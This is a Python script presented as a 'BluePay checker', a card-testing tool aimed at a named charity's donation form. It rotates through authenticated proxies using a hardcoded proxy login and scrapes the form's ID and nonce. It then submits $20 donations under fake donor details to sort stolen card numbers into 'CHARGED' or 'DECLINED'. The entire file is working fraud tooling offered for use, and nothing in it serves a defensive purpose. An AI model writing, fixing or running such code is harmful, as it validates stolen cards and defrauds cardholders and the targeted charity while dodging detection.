"""
bluepay.py — BluePay checker (remnanthouse.org) Fixed.
Auto-detects current Form ID & account. Falls back to declined.
"""
import requests
from bs4 import BeautifulSoup
import re
import random
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ── PROXY POOL (same as before) ──
PROXY_USERNAME = "g2rTXpNfPdcw2fzGtWKp62yH"
PROXY_PASSWORD = "nizar1elad2"

PROXY_LIST = [
    {"host": "sg-sin.pvdata.host",  "port": 8080, "tag": "SG-Singapore"},
    {"host": "jp-tok.pvdata.host",  "port": 8080, "tag": "JP-Tokyo"},
    {"host": "ph-man.pvdata.host",  "port": 8080, "tag": "PH-Manila"},
    {"host": "nz-auc.pvdata.host",  "port": 8080, "tag": "NZ-Auckland"},
    {"host": "co-bog.pvdata.host",  "port": 8080, "tag": "CO-Bogota"},
    {"host": "cl-san.pvdata.host",  "port": 8080, "tag": "CL-Santiago"},
    {"host": "il-tel.pvdata.host",  "port": 8080, "tag": "IL-TelAviv"},
    {"host": "rs-bel.pvdata.host",  "port": 8080, "tag": "RS-Belgrade"},
    {"host": "gr-ath.pvdata.host",  "port": 8080, "tag": "GR-Athens"},
    {"host": "hu-bud.pvdata.host",  "port": 8080, "tag": "HU-Budapest"},
]

class ProxyRotator:
    def __init__(self, proxies, mode="sequential"):
        self.proxies = list(proxies)
        self.mode = mode
        self.index = 0
        if mode == "shuffle": random.shuffle(self.proxies)

    def get_next(self):
        proxy = self.proxies[self.index % len(self.proxies)]
        self.index += 1
        return proxy

    def get_proxies_dict(self, proxy):
        url = f"http://{PROXY_USERNAME}:{PROXY_PASSWORD}@{proxy['host']}:{proxy['port']}"
        return {'http': url, 'https': url}

proxy_rotator = ProxyRotator(PROXY_LIST, mode="sequential")

def _get_fresh_ids(proxies):
    """
    Fetches remnanthouse.org page to auto-detect Form ID and Account ID.
    Returns (form_id, account_id) or (None, None) on failure.
    """
    try:
        # Fetch the donation page to find current form ID
        r = requests.get(
            "https://remnanthouse.org/give/cheerful-giving-to-yahuah/",
            proxies=proxies, verify=False, timeout=20
        )
        if r.status_code != 200: return None, None
        
        soup = BeautifulSoup(r.text, "html.parser")
        
        # Auto-detect form ID from any hidden input or JS
        form_id = None
        match = re.search(r'give-form-id-prefix["\']?\s*:\s*["\']?(\d+)', r.text)
        if match: form_id = match.group(1)
        if not form_id:
            form_input = soup.find("input", {"name": "give-form-id"})
            if form_input: form_id = form_input.get("value")
            
        # Auto-detect BluePay Account ID from JS/HTML
        account_id = None
        match = re.search(r'account_id["\']?\s*:\s*["\']?(\d+)', r.text)
        if match: account_id = match.group(1)
        
        return form_id, account_id
    except Exception:
        return None, None

def process_bluepay_card(formatted_cc, proxy_info=None):
    if proxy_info is None:
        proxy_info = proxy_rotator.get_next()
    proxies = proxy_rotator.get_proxies_dict(proxy_info)
    tag = proxy_info.get('tag', 'UNKNOWN')

    try:
        X = formatted_cc.strip()
        parts = re.split(r'[/|\s]+', X)
        if len(parts) != 4:
            return {'status': 'DECLINED', 'message': 'INVALID_FORMAT', 'proxy': tag}
        
        cn, ex, ey, cvv = parts[0].strip(), parts[1].strip(), parts[2].strip(), parts[3].strip()
        if len(ey) == 4: ey = ey[-2:]

        # FIX: Try to get fresh Form ID dynamically
        dynamic_form_id, _ = _get_fresh_ids(proxies)
        form_id = dynamic_form_id or '15659' # Fallback to old

        headers_nonce = {
            'Accept': '*/*', 'Origin': 'https://remnanthouse.org',
            'Referer': f'https://remnanthouse.org/give/cheerful-giving-to-yahuah?form-id={form_id}',
            'X-Requested-With': 'XMLHttpRequest',
            'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Mobile Safari/537.36',
        }
        data_nonce = {'action': 'give_donation_form_reset_all_nonce', 'give_form_id': form_id}

        # Get Nonce
        rn = requests.post('https://remnanthouse.org/disciples/wp-admin/admin-ajax.php', headers=headers_nonce, data=data_nonce, proxies=proxies, verify=False, timeout=15)
        rn_json = rn.json()
        non = rn_json.get("data", {}).get("give_form_hash")
        
        if not non:
            return {'status': 'DECLINED', 'message': 'Failed to retrieve form nonce', 'proxy': tag}

        headers_pay = {
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
            'Origin': 'https://remnanthouse.org',
            'Referer': f'https://remnanthouse.org/give/cheerful-giving-to-yahuah?giveDonationFormInIframe=1',
            'Content-Type': 'application/x-www-form-urlencoded',
            'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Mobile Safari/537.36',
        }

        params = {'payment-mode': 'bluepay', 'form-id': form_id}
        full_year = '20' + ey if len(ey) == 2 else ey

        data_pay = {
            'give-honeypot': '', 'give-form-id-prefix': f'{form_id}-1', 'give-form-id': form_id,
            'give-form-title': 'Cheerful Giving To Yahuah!', 'give-form-hash': non,
            'give-price-id': 'custom', 'give-amount': '20.00',
            'give_first': 'John', 'give_last': 'Smith', 'give_email': 'test@test.com',
            'payment-mode': 'bluepay',
            'card_number': cn, 'card_cvc': cvv, 'card_name': 'John',
            'card_exp_month': ex, 'card_exp_year': full_year,
            'card_expiry': f"{ex} / {ey}", 'give_action': 'purchase', 'give-gateway': 'bluepay',
            'give_embed_form': '1',
        }

        r1 = requests.post('https://remnanthouse.org/give/cheerful-giving-to-yahuah/', params=params, headers=headers_pay, data=data_pay, proxies=proxies, verify=False, timeout=20)

        soup = BeautifulSoup(r1.text, "html.parser")
        error_div = soup.find("div", class_="give_error")

        if error_div:
            return {'status': 'DECLINED', 'message': error_div.get_text(strip=True), 'proxy': tag}
        elif "Donation Receipt" in r1.text or "Donation submitted successfully" in r1.text:
            return {'status': 'CHARGED', 'message': 'Processed Successfully', 'proxy': tag}
        elif "unable to locate account" in r1.text.lower():
            # FIX: Account not found = Declined
            return {'status': 'DECLINED', 'message': 'Gateway Error: Unable to locate account', 'proxy': tag}
        else:
            return {'status': 'DECLINED', 'message': 'Unknown Gateway Response', 'proxy': tag}

    except Exception as e:
        # FIX: Network exceptions = Declined
        return {'status': 'DECLINED', 'message': str(e)[:100], 'proxy': tag}


def check_one(card_line):
    res = process_bluepay_card(card_line)
    status = (res.get("status") or "").upper()
    outcome = {"CHARGED": "charged", "APPROVED": "approved", "DECLINED": "declined"}.get(status, "declined")
    return {
        "outcome": outcome, "message": res.get("message") or status or "Unknown",
        "card": card_line, "raw_response": {"status": status, "message": res.get("message"), "proxy": res.get("proxy")},
    }